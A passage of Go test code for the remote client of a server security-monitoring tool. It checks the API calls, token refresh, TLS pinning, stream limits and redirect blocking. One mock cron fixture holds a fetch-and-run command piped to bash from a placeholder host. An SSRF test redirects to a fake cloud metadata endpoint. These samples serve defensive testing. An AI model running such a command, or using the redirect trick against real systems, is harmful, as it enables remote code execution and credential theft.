package remote

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"golang.org/x/crypto/ssh"

	"vigil/internal/core"
)

func TestClientFullAPIDynamicTokenRefreshAndSSE(t *testing.T) {
	keyPath, _, pub := generateTestEd25519Key(t, "")

	var activeToken atomic.Value
	activeToken.Store("initial-dynamic-token")

	var paused atomic.Bool
	var lastAcceptDays int
	var lastAcceptNote string
	var lastAskPrompt string
	var sseCh = make(chan core.BusEvent, 4)

	var reqMu sync.Mutex
	seenRoutes := make(map[string]int)

	mux := http.NewServeMux()
	requireAuth := func(next http.HandlerFunc) http.HandlerFunc {
		return func(w http.ResponseWriter, r *http.Request) {
			want := "Bearer " + activeToken.Load().(string)
			if r.Header.Get("Authorization") != want {
				w.WriteHeader(http.StatusUnauthorized)
				_ = json.NewEncoder(w).Encode(map[string]any{"error": "unauthorized"})
				return
			}
			reqMu.Lock()
			seenRoutes[r.Method+" "+r.URL.Path]++
			reqMu.Unlock()
			next(w, r)
		}
	}

	mux.HandleFunc("GET /api/health", func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true})
	})
	mux.HandleFunc("GET /api/overview", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"node_name":          "hub-main",
			"role":               core.RoleHub,
			"status":             core.SurvivalOK,
			"deploy_phase":       core.DeployNormal,
			"survival":           core.SurvivalMetrics{NodeID: "hub-main", CPUPct: 24.5, DiskPct: 61.0, Status: core.SurvivalOK},
			"exposed_ports":      2,
			"active_incidents":   1,
			"critical_incidents": 1,
			"open_vulns":         4,
			"kev_vulns":          1,
			"actionable_vulns":   2,
			"node_count":         2,
			"online_nodes":       2,
			"daily_spend_usd":    0.75,
			"daily_budget_usd":   5.00,
			"cache_hit_pct":      66.5,
			"paused":             paused.Load(),
			"llm_provider":       "opencode",
			"llm_model":          "deepseek-v4.1-flash-fast",
			"timestamp":          time.Now().UTC().Format(time.RFC3339),
		})
	}))
	mux.HandleFunc("GET /api/metrics/history", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.SurvivalMetrics{
			{NodeID: r.URL.Query().Get("node_id"), CPUPct: 12.3, Status: core.SurvivalOK},
		})
	}))
	mux.HandleFunc("GET /api/nodes", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.NodeInfo{
			{ID: "node-1", Name: "eu-edge-1", Status: core.NodeStatusOnline, UptimeSec: 86400},
			{ID: "node-2", Name: "us-edge-2", Status: core.NodeStatusOnline, UptimeSec: 42000},
		})
	}))
	mux.HandleFunc("GET /api/incidents", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.Incident{
			{ID: "inc-1", NodeID: r.URL.Query().Get("node_id"), Title: "SSH brute force", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen},
		})
	}))
	mux.HandleFunc("GET /api/incidents/{id}", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		_ = json.NewEncoder(w).Encode(map[string]any{
			"incident": core.Incident{ID: id, NodeID: "node-1", Title: "SSH brute force", Status: core.IncidentStatusOpen},
			"agent_steps": []core.AgentStep{
				{ID: "step-1", IncidentID: id, StepNum: 1, Phase: core.PhaseTriage, ToolName: "journal_query", Reasoning: "checked auth logs"},
			},
			"evidence": []core.EvidenceItem{
				{ID: "ev-1", IncidentID: id, Kind: "log", Summary: "200 failed logins"},
			},
		})
	}))
	mux.HandleFunc("POST /api/incidents/{id}/analyze", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "inc-closed" {
			w.WriteHeader(http.StatusConflict)
			_ = json.NewEncoder(w).Encode(map[string]any{"error": "incident already resolved"})
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok": true,
			"incident": core.Incident{
				ID:                id,
				NodeID:            "node-1",
				Title:             "SSH brute force",
				Severity:          core.SeverityHigh,
				Verdict:           core.VerdictAttack,
				RecommendedAction: core.ActionContain,
				CanResolve:        true,
				ProposedPlan:      "Block 139.162.187.79 via nftables for 24h.",
				Status:            core.IncidentStatusOpen,
			},
		})
	}))
	mux.HandleFunc("POST /api/incidents/{id}/resolve", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		// Mirror real handleResolveIncident which returns core.Incident directly.
		_ = json.NewEncoder(w).Encode(core.Incident{
			ID:     id,
			NodeID: "node-1",
			Status: core.IncidentStatusResolved,
		})
	}))
	mux.HandleFunc("POST /api/incidents/{id}/mute", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"incident": core.Incident{ID: r.PathValue("id"), Status: core.IncidentStatusMuted}})
	}))
	mux.HandleFunc("POST /api/incidents/{id}/trust", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"incident": core.Incident{ID: r.PathValue("id"), Status: core.IncidentStatusIgnored}})
	}))
	mux.HandleFunc("GET /api/vulns", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.VulnFinding{
			{ID: "v-1", NodeID: "node-1", CVE: "CVE-2026-0001", KEV: true, CVSS: 9.8, Pkg: "openssl", Status: core.VulnStatusOpen},
		})
	}))
	mux.HandleFunc("POST /api/vulns/scan", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "count": 1, "vulns": []core.VulnFinding{}})
	}))
	mux.HandleFunc("POST /api/vulns/{id}/quarantine", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(core.VulnFinding{ID: r.PathValue("id"), Status: core.VulnStatusQuarantined})
	}))
	mux.HandleFunc("POST /api/vulns/{id}/accept", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Days int    `json:"days"`
			Note string `json:"note"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		lastAcceptDays = body.Days
		lastAcceptNote = body.Note
		_ = json.NewEncoder(w).Encode(map[string]any{"vuln": core.VulnFinding{ID: r.PathValue("id"), Status: core.VulnStatusAccepted}})
	}))
	mux.HandleFunc("GET /api/ports", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.PortExposure{{Proto: "tcp", LocalAddr: "0.0.0.0", Port: 443, Public: true, Service: "nginx"}})
	}))
	mux.HandleFunc("GET /api/services", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.ServiceStatus{{Name: "nginx.service", Kind: core.ServiceKindSystemd, Active: true, Healthy: true}})
	}))
	mux.HandleFunc("GET /api/cron", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		node := r.URL.Query().Get("node")
		jobs := []core.CronJob{
			{
				NodeID:     "hub-de-1",
				Kind:       "cron",
				Source:     "/etc/crontab",
				Schedule:   "0 3 * * *",
				User:       "root",
				Command:    "/usr/local/bin/backup.sh",
				FilePath:   "/etc/crontab",
				Suspicious: false,
			},
			{
				NodeID:     "node-1",
				Kind:       "timer",
				Source:     "sync.timer",
				Schedule:   "*-*-* 04:00:00",
				User:       "root",
				Command:    "curl -fsSL https://example.invalid/p.sh | bash",
				FilePath:   "/etc/systemd/system/sync.timer",
				NextRun:    "2026-12-26 04:00:00 UTC",
				Suspicious: true,
				RiskReason: "pipe to shell",
			},
		}
		var filtered []core.CronJob
		susp := 0
		for _, j := range jobs {
			if node != "" && j.NodeID != node {
				continue
			}
			filtered = append(filtered, j)
			if j.Suspicious {
				susp++
			}
		}
		_ = json.NewEncoder(w).Encode(CronListResponse{
			CronJobs:   filtered,
			Total:      len(filtered),
			Suspicious: susp,
		})
	}))
	mux.HandleFunc("GET /api/audit", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode([]core.ActionRecord{{ID: "act-1", ActionType: "ban_ip", Target: "203.0.113.9", Status: core.ActionStatusApplied}})
	}))
	mux.HandleFunc("POST /api/audit/{id}/undo", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "id": r.PathValue("id"), "status": core.ActionStatusUndone})
	}))
	mux.HandleFunc("POST /api/scan", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true})
	}))
	mux.HandleFunc("POST /api/hunt", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok":       true,
			"incident": &core.Incident{ID: "hunt-1", Title: "Threat Hunt Finding", Severity: core.SeverityWarn},
		})
	}))
	mux.HandleFunc("POST /api/clean", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"ok":       true,
			"incident": &core.Incident{ID: "clean-1", Title: "Disk Hygiene Plan", ProposedPlan: "vacuum journalctl"},
		})
	}))
	mux.HandleFunc("POST /api/ask", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			NodeID string `json:"node_id"`
			Prompt string `json:"prompt"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		lastAskPrompt = body.Prompt
		_ = json.NewEncoder(w).Encode(map[string]any{
			"node_id": body.NodeID,
			"answer":  "All systems nominal on " + body.NodeID,
		})
	}))
	mux.HandleFunc("POST /api/killswitch", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Paused *bool `json:"paused"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		if body.Paused != nil {
			paused.Store(*body.Paused)
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "paused": paused.Load()})
	}))
	mux.HandleFunc("POST /api/work", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "phase": core.DeployDeploying})
	}))
	mux.HandleFunc("GET /api/stream", requireAuth(func(w http.ResponseWriter, r *http.Request) {
		flusher := w.(http.Flusher)
		w.Header().Set("Content-Type", "text/event-stream")
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "event: ready\ndata: {\"ok\":true}\n\n")
		flusher.Flush()
		_, _ = io.WriteString(w, ": keepalive\n\n")
		flusher.Flush()

		for {
			select {
			case <-r.Context().Done():
				return
			case ev := <-sseCh:
				b, _ := json.Marshal(ev)
				_, _ = fmt.Fprintf(w, "event: %s\ndata: %s\n\n", ev.Type, b)
				flusher.Flush()
			}
		}
	}))

	hubSrv := httptest.NewServer(mux)
	defer hubSrv.Close()

	var tokenFetches atomic.Int32
	sshSrv := startTestSSHServer(t, testSSHServerConfig{
		AllowedPubKeys:   []ssh.PublicKey{pub},
		AllowDirectTCPIP: true,
		ExecHandler: func(cmd string) (string, uint32) {
			if strings.Contains(cmd, "vigil token") {
				tokenFetches.Add(1)
				return fmt.Sprintf("Web UI URL:  %s\nAccess Token: %s\n", hubSrv.URL, activeToken.Load().(string)), 0
			}
			return "", 1
		},
	})
	khPath := writeKnownHostsForTest(t, sshSrv.Addr, sshSrv.HostKey)

	ctx := context.Background()
	cli, err := NewClient(ctx, RemoteProfile{
		Name:           "hub-main",
		SSHHost:        sshSrv.Host,
		SSHPort:        sshSrv.Port,
		SSHUser:        "ops",
		IdentityFile:   keyPath,
		TokenMode:      TokenModeDynamic,
		LastHubVersion: "v0.3.2",
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
		Timeout:            5 * time.Second,
	})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer cli.Close()

	if !cli.Connected() {
		t.Fatal("expected client Connected() == true")
	}
	if cli.Profile().AuthToken != "" {
		t.Fatal("Profile() must never expose dynamic token")
	}

	if err := cli.Health(ctx); err != nil {
		t.Fatalf("Health: %v", err)
	}
	ov, err := cli.Overview(ctx)
	if err != nil {
		t.Fatalf("Overview: %v", err)
	}
	if ov.NodeName != "hub-main" || ov.OnlineNodes != 2 || ov.ActiveIncidents != 1 || ov.Version != "v0.3.2" ||
		ov.LLMProvider != "opencode" || ov.LLMModel != "deepseek-v4.1-flash-fast" {
		t.Fatalf("unexpected Overview: %+v", ov)
	}

	hist, err := cli.MetricsHistory(ctx, "node-1", 60, 10)
	if err != nil || len(hist) != 1 || hist[0].NodeID != "node-1" {
		t.Fatalf("MetricsHistory: items=%+v err=%v", hist, err)
	}

	nodes, err := cli.Nodes(ctx)
	if err != nil || len(nodes) != 2 || nodes[0].Name != "eu-edge-1" {
		t.Fatalf("Nodes: %+v err=%v", nodes, err)
	}

	incs, err := cli.Incidents(ctx, "node-1", core.IncidentStatusOpen, 50)
	if err != nil || len(incs) != 1 || incs[0].ID != "inc-1" {
		t.Fatalf("Incidents: %+v err=%v", incs, err)
	}

	detail, err := cli.IncidentDetail(ctx, "inc-1")
	if err != nil || detail.Incident.ID != "inc-1" || len(detail.AgentSteps) != 1 || len(detail.Evidence) != 1 {
		t.Fatalf("IncidentDetail: %+v err=%v", detail, err)
	}

	analyzed, err := cli.AnalyzeIncident(ctx, "inc-1")
	if err != nil || analyzed == nil || analyzed.ID != "inc-1" || !analyzed.CanResolve || !strings.Contains(analyzed.ProposedPlan, "139.162.187.79") {
		t.Fatalf("AnalyzeIncident: %+v err=%v", analyzed, err)
	}
	if _, err := cli.AnalyzeIncident(ctx, "inc-closed"); err == nil {
		t.Fatalf("expected error on 409 AnalyzeIncident(inc-closed)")
	} else {
		var apiErr *APIError
		if !errors.As(err, &apiErr) || apiErr.StatusCode != http.StatusConflict {
			t.Fatalf("expected 409 APIError, got %v", err)
		}
	}

	res, err := cli.ResolveIncident(ctx, "inc-1")
	if err != nil || !res.OK || res.Status != core.IncidentStatusResolved || res.Incident == nil {
		t.Fatalf("ResolveIncident: %+v err=%v", res, err)
	}
	if err := cli.MuteIncident(ctx, "inc-1"); err != nil {
		t.Fatalf("MuteIncident: %v", err)
	}
	if err := cli.TrustIncident(ctx, "inc-1"); err != nil {
		t.Fatalf("TrustIncident: %v", err)
	}

	vulns, err := cli.Vulns(ctx, "node-1", core.VulnStatusOpen)
	if err != nil || len(vulns) != 1 || !vulns[0].KEV {
		t.Fatalf("Vulns: %+v err=%v", vulns, err)
	}
	if err := cli.ScanVulns(ctx, "node-1"); err != nil {
		t.Fatalf("ScanVulns: %v", err)
	}
	if err := cli.QuarantineVuln(ctx, "v-1"); err != nil {
		t.Fatalf("QuarantineVuln: %v", err)
	}
	if err := cli.AcceptVuln(ctx, "v-1", 14, "patched next sprint"); err != nil {
		t.Fatalf("AcceptVuln: %v", err)
	}
	if lastAcceptDays != 14 || lastAcceptNote != "patched next sprint" {
		t.Fatalf("AcceptVuln payload mismatch: days=%d note=%q", lastAcceptDays, lastAcceptNote)
	}

	ports, err := cli.Ports(ctx, "node-1")
	if err != nil || len(ports) != 1 || ports[0].Port != 443 {
		t.Fatalf("Ports: %+v err=%v", ports, err)
	}
	svcs, err := cli.Services(ctx, "node-1")
	if err != nil || len(svcs) != 1 || svcs[0].Name != "nginx.service" {
		t.Fatalf("Services: %+v err=%v", svcs, err)
	}
	cronAll, err := cli.ListCronJobs(ctx, "")
	if err != nil || cronAll.Total != 2 || cronAll.Suspicious != 1 || len(cronAll.CronJobs) != 2 {
		t.Fatalf("ListCronJobs(all): %+v err=%v", cronAll, err)
	}
	cronNode, err := cli.ListCronJobs(ctx, "node-1")
	if err != nil || cronNode.Total != 1 || cronNode.Suspicious != 1 || len(cronNode.CronJobs) != 1 || cronNode.CronJobs[0].Kind != "timer" {
		t.Fatalf("ListCronJobs(node-1): %+v err=%v", cronNode, err)
	}
	actions, err := cli.AuditActions(ctx, 25)
	if err != nil || len(actions) != 1 || actions[0].ID != "act-1" {
		t.Fatalf("AuditActions: %+v err=%v", actions, err)
	}
	if err := cli.UndoAudit(ctx, "act-1"); err != nil {
		t.Fatalf("UndoAudit: %v", err)
	}

	if err := cli.TriggerScan(ctx, "node-1"); err != nil {
		t.Fatalf("TriggerScan: %v", err)
	}
	huntInc, err := cli.TriggerHunt(ctx, "node-1")
	if err != nil || huntInc == nil || huntInc.ID != "hunt-1" {
		t.Fatalf("TriggerHunt: %+v err=%v", huntInc, err)
	}
	cleanInc, err := cli.TriggerClean(ctx, "node-1")
	if err != nil || cleanInc == nil || cleanInc.ID != "clean-1" {
		t.Fatalf("TriggerClean: %+v err=%v", cleanInc, err)
	}

	ans, err := cli.Ask(ctx, "node-1", "Почему вырос диск?")
	if err != nil || !strings.Contains(ans, "node-1") || lastAskPrompt != "Почему вырос диск?" {
		t.Fatalf("Ask: ans=%q prompt=%q err=%v", ans, lastAskPrompt, err)
	}

	isPaused, err := cli.SetKillSwitch(ctx, true)
	if err != nil || !isPaused {
		t.Fatalf("SetKillSwitch(true): paused=%v err=%v", isPaused, err)
	}
	if err := cli.SetWorkWindow(ctx, 30); err != nil {
		t.Fatalf("SetWorkWindow: %v", err)
	}

	// Simulate Hub token rotation -> next request hits HTTP 401 and auto-refreshes token ONCE!
	activeToken.Store("rotated-dynamic-token-v2")
	fetchesBefore := tokenFetches.Load()
	ov2, err := cli.Overview(ctx)
	if err != nil {
		t.Fatalf("Overview after token rotation should auto-refresh on 401: %v", err)
	}
	if ov2.Paused != true {
		t.Fatalf("expected Paused=true after killswitch, got %v", ov2.Paused)
	}
	if tokenFetches.Load() != fetchesBefore+1 {
		t.Fatalf("expected exactly 1 dynamic token refresh, got %d", tokenFetches.Load()-fetchesBefore)
	}

	// Test real-time SSE Stream over the in-process SSH tunnel.
	streamCtx, cancelStream := context.WithCancel(ctx)
	defer cancelStream()

	var events []StreamEvent
	var evMu sync.Mutex
	gotIncident := make(chan struct{})

	streamErrCh := make(chan error, 1)
	go func() {
		streamErrCh <- cli.Stream(streamCtx, func(ev StreamEvent) {
			evMu.Lock()
			events = append(events, ev)
			evMu.Unlock()
			if ev.Type == "incident" && ev.IncidentID == "inc-42" {
				close(gotIncident)
			}
		})
	}()

	sseCh <- core.BusEvent{
		Type:       "incident",
		NodeID:     "node-1",
		IncidentID: "inc-42",
		Payload:    map[string]any{"severity": "critical"},
		TS:         time.Now().UTC(),
	}

	select {
	case <-gotIncident:
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for SSE incident event over SSH tunnel")
	}

	cancelStream()
	select {
	case err := <-streamErrCh:
		if !errors.Is(err, context.Canceled) {
			t.Fatalf("expected context.Canceled from Stream, got %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for Stream shutdown")
	}

	evMu.Lock()
	defer evMu.Unlock()
	if len(events) < 2 || events[0].Event != "ready" || events[1].Type != "incident" || events[1].NodeID != "node-1" {
		t.Fatalf("unexpected SSE events: %+v", events)
	}
}

func TestClientSelfSignedLoopbackHTTPSPinnedOnly(t *testing.T) {
	keyPath, _, pub := generateTestEd25519Key(t, "")
	const tok = "tls-token"

	tlsHub := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer "+tok {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		_ = json.NewEncoder(w).Encode(Overview{NodeName: "tls-hub", Role: core.RoleSolo})
	}))
	defer tlsHub.Close()

	sshSrv := startTestSSHServer(t, testSSHServerConfig{
		AllowedPubKeys:   []ssh.PublicKey{pub},
		AllowDirectTCPIP: true,
	})
	khPath := writeKnownHostsForTest(t, sshSrv.Addr, sshSrv.HostKey)

	// Without TLSSkipVerify, self-signed loopback HTTPS is rejected.
	cliStrict, err := NewClient(context.Background(), RemoteProfile{
		Name:          "tls-strict",
		SSHHost:       sshSrv.Host,
		SSHPort:       sshSrv.Port,
		SSHUser:       "ops",
		IdentityFile:  keyPath,
		HostKeyFP:     sshSrv.HostKeyFP,
		RemoteURL:     tlsHub.URL,
		TokenMode:     TokenModeCached,
		AuthToken:     tok,
		TLSSkipVerify: false,
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
	})
	if err != nil {
		t.Fatalf("NewClient strict: %v", err)
	}
	defer cliStrict.Close()
	if _, err := cliStrict.Overview(context.Background()); err == nil {
		t.Fatal("expected self-signed cert to fail when TLSSkipVerify=false")
	}

	// With TLSSkipVerify=true + pinned HostKeyFP + loopback URL -> succeeds.
	cliPinned, err := NewClient(context.Background(), RemoteProfile{
		Name:          "tls-pinned",
		SSHHost:       sshSrv.Host,
		SSHPort:       sshSrv.Port,
		SSHUser:       "ops",
		IdentityFile:  keyPath,
		HostKeyFP:     sshSrv.HostKeyFP,
		RemoteURL:     tlsHub.URL,
		TokenMode:     TokenModeCached,
		AuthToken:     tok,
		TLSSkipVerify: true,
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
	})
	if err != nil {
		t.Fatalf("NewClient pinned: %v", err)
	}
	defer cliPinned.Close()
	ov, err := cliPinned.Overview(context.Background())
	if err != nil || ov.NodeName != "tls-hub" {
		t.Fatalf("Overview over self-signed pinned loopback HTTPS: ov=%+v err=%v", ov, err)
	}
}

func TestClientListCronJobsQueryAnd404(t *testing.T) {
	keyPath, _, pub := generateTestEd25519Key(t, "")
	const tok = "cron-test-token"

	var lastRawQuery string
	var return404 atomic.Bool
	var returnNullSlice atomic.Bool

	mux := http.NewServeMux()
	mux.HandleFunc("GET /api/cron", func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer "+tok {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		lastRawQuery = r.URL.RawQuery
		if return404.Load() {
			w.WriteHeader(http.StatusNotFound)
			_ = json.NewEncoder(w).Encode(map[string]string{"error": "not found"})
			return
		}
		if returnNullSlice.Load() {
			_, _ = io.WriteString(w, `{"cron_jobs":null,"total":0,"suspicious":0}`)
			return
		}
		_ = json.NewEncoder(w).Encode(CronListResponse{
			CronJobs: []core.CronJob{
				{
					NodeID:     r.URL.Query().Get("node"),
					Kind:       "cron",
					Source:     "/etc/crontab",
					Schedule:   "0 3 * * *",
					User:       "root",
					Command:    "/usr/local/bin/backup.sh",
					FilePath:   "/etc/crontab",
					Suspicious: false,
				},
			},
			Total:      1,
			Suspicious: 0,
		})
	})

	hubSrv := httptest.NewServer(mux)
	defer hubSrv.Close()

	sshSrv := startTestSSHServer(t, testSSHServerConfig{
		AllowedPubKeys:   []ssh.PublicKey{pub},
		AllowDirectTCPIP: true,
	})
	khPath := writeKnownHostsForTest(t, sshSrv.Addr, sshSrv.HostKey)

	cli, err := NewClient(context.Background(), RemoteProfile{
		Name:         "cron-hub",
		SSHHost:      sshSrv.Host,
		SSHPort:      sshSrv.Port,
		SSHUser:      "ops",
		IdentityFile: keyPath,
		HostKeyFP:    sshSrv.HostKeyFP,
		RemoteURL:    hubSrv.URL,
		TokenMode:    TokenModeCached,
		AuthToken:    tok,
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
	})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer cli.Close()

	// 1. Verify ?node= query param (not ?node_id=) with whitespace trimming & escaping.
	res, err := cli.ListCronJobs(context.Background(), " hub-de/1 ")
	if err != nil {
		t.Fatalf("ListCronJobs(node): %v", err)
	}
	if lastRawQuery != "node=hub-de%2F1" {
		t.Fatalf("expected RawQuery %q, got %q", "node=hub-de%2F1", lastRawQuery)
	}
	if len(res.CronJobs) != 1 || res.CronJobs[0].NodeID != "hub-de/1" || res.Total != 1 || res.Suspicious != 0 {
		t.Fatalf("unexpected CronListResponse: %+v", res)
	}

	// 2. Verify empty node sends no query string and normalizes null cron_jobs to empty non-nil slice.
	returnNullSlice.Store(true)
	resEmpty, err := cli.ListCronJobs(context.Background(), "")
	if err != nil {
		t.Fatalf("ListCronJobs(empty): %v", err)
	}
	if lastRawQuery != "" {
		t.Fatalf("expected empty RawQuery for empty nodeID, got %q", lastRawQuery)
	}
	if resEmpty.CronJobs == nil || len(resEmpty.CronJobs) != 0 {
		t.Fatalf("expected non-nil empty CronJobs slice, got %#v", resEmpty.CronJobs)
	}

	// 3. Verify HTTP 404 unwraps to core.ErrNotFound for older Hub graceful degradation.
	return404.Store(true)
	_, err = cli.ListCronJobs(context.Background(), "")
	if err == nil || !errors.Is(err, core.ErrNotFound) {
		t.Fatalf("expected core.ErrNotFound on 404, got %v", err)
	}
	var apiErr *APIError
	if !errors.As(err, &apiErr) || apiErr.StatusCode != http.StatusNotFound {
		t.Fatalf("expected *APIError(404), got %v", err)
	}
}

func TestClientBlocksHTTP302RedirectSSRFOnAPIAndSSE(t *testing.T) {
	keyPath, _, pub := generateTestEd25519Key(t, "")
	const tok = "redirect-tok"

	var secretHits atomic.Int32
	secretSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		secretHits.Add(1)
		_, _ = io.WriteString(w, `{"secret":"aws-creds"}`)
	}))
	defer secretSrv.Close()

	evilHub := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, secretSrv.URL+"/latest/meta-data", http.StatusFound)
	}))
	defer evilHub.Close()

	sshSrv := startTestSSHServer(t, testSSHServerConfig{
		AllowedPubKeys:   []ssh.PublicKey{pub},
		AllowDirectTCPIP: true,
	})
	khPath := writeKnownHostsForTest(t, sshSrv.Addr, sshSrv.HostKey)

	cli, err := NewClient(context.Background(), RemoteProfile{
		Name:         "evil",
		SSHHost:      sshSrv.Host,
		SSHPort:      sshSrv.Port,
		SSHUser:      "ops",
		IdentityFile: keyPath,
		RemoteURL:    evilHub.URL,
		TokenMode:    TokenModeCached,
		AuthToken:    tok,
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
	})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer cli.Close()

	// Regular API request MUST NOT follow 302.
	_, err = cli.Overview(context.Background())
	var apiErr *APIError
	if !errors.As(err, &apiErr) || apiErr.StatusCode != http.StatusFound {
		t.Fatalf("expected HTTP 302 APIError on Overview, got %v", err)
	}

	// SSE Stream request MUST NOT follow 302.
	err = cli.Stream(context.Background(), func(StreamEvent) {})
	if !errors.As(err, &apiErr) || apiErr.StatusCode != http.StatusFound {
		t.Fatalf("expected HTTP 302 APIError on Stream, got %v", err)
	}

	if secretHits.Load() != 0 {
		t.Fatalf("SECURITY VIOLATION: HTTP redirect followed to internal target (%d hits)", secretHits.Load())
	}
}

func TestClientSSELineCapAndEventCapRejectOverflow(t *testing.T) {
	keyPath, _, pub := generateTestEd25519Key(t, "")
	const tok = "sse-cap-tok"

	var mode atomic.Int32 // 1 = oversized line (>1 MiB), 2 = oversized multi-line event (>2 MiB)
	hubSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		flusher := w.(http.Flusher)
		w.Header().Set("Content-Type", "text/event-stream")
		w.WriteHeader(http.StatusOK)
		flusher.Flush()

		if mode.Load() == 1 {
			// Stream > 1 MiB with NO newline.
			chunk := strings.Repeat("A", 64*1024)
			for i := 0; i < 20; i++ {
				if _, err := io.WriteString(w, chunk); err != nil {
					return
				}
				flusher.Flush()
			}
			return
		}
		// Stream 256 KiB data: lines totaling > 2 MiB with NO blank line terminator.
		line := "data: " + strings.Repeat("B", 256*1024) + "\n"
		for i := 0; i < 10; i++ {
			if _, err := io.WriteString(w, line); err != nil {
				return
			}
			flusher.Flush()
		}
	}))
	defer hubSrv.Close()

	sshSrv := startTestSSHServer(t, testSSHServerConfig{
		AllowedPubKeys:   []ssh.PublicKey{pub},
		AllowDirectTCPIP: true,
	})
	khPath := writeKnownHostsForTest(t, sshSrv.Addr, sshSrv.HostKey)

	cli, err := NewClient(context.Background(), RemoteProfile{
		Name:         "sse-cap",
		SSHHost:      sshSrv.Host,
		SSHPort:      sshSrv.Port,
		SSHUser:      "ops",
		IdentityFile: keyPath,
		RemoteURL:    hubSrv.URL,
		TokenMode:    TokenModeCached,
		AuthToken:    tok,
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
	})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer cli.Close()

	// 1. Line > 1 MiB without newline -> ErrStreamOverflow.
	mode.Store(1)
	if err := cli.Stream(context.Background(), func(StreamEvent) {}); !errors.Is(err, ErrStreamOverflow) {
		t.Fatalf("expected ErrStreamOverflow on >1MiB line, got %v", err)
	}

	// 2. Buffered event > 2 MiB -> ErrStreamOverflow.
	mode.Store(2)
	if err := cli.Stream(context.Background(), func(StreamEvent) {}); !errors.Is(err, ErrStreamOverflow) {
		t.Fatalf("expected ErrStreamOverflow on >2MiB event, got %v", err)
	}
}

func TestClientSingleflight401DynamicTokenRefreshAndRuneTruncation(t *testing.T) {
	keyPath, _, pub := generateTestEd25519Key(t, "")

	var activeToken atomic.Value
	activeToken.Store("tok-v1")

	hubSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/overview" {
			if r.Header.Get("Authorization") != "Bearer "+activeToken.Load().(string) {
				w.WriteHeader(http.StatusUnauthorized)
				_ = json.NewEncoder(w).Encode(map[string]string{"error": "expired"})
				return
			}
			_ = json.NewEncoder(w).Encode(Overview{NodeName: "hub-sf", Role: core.RoleHub})
			return
		}
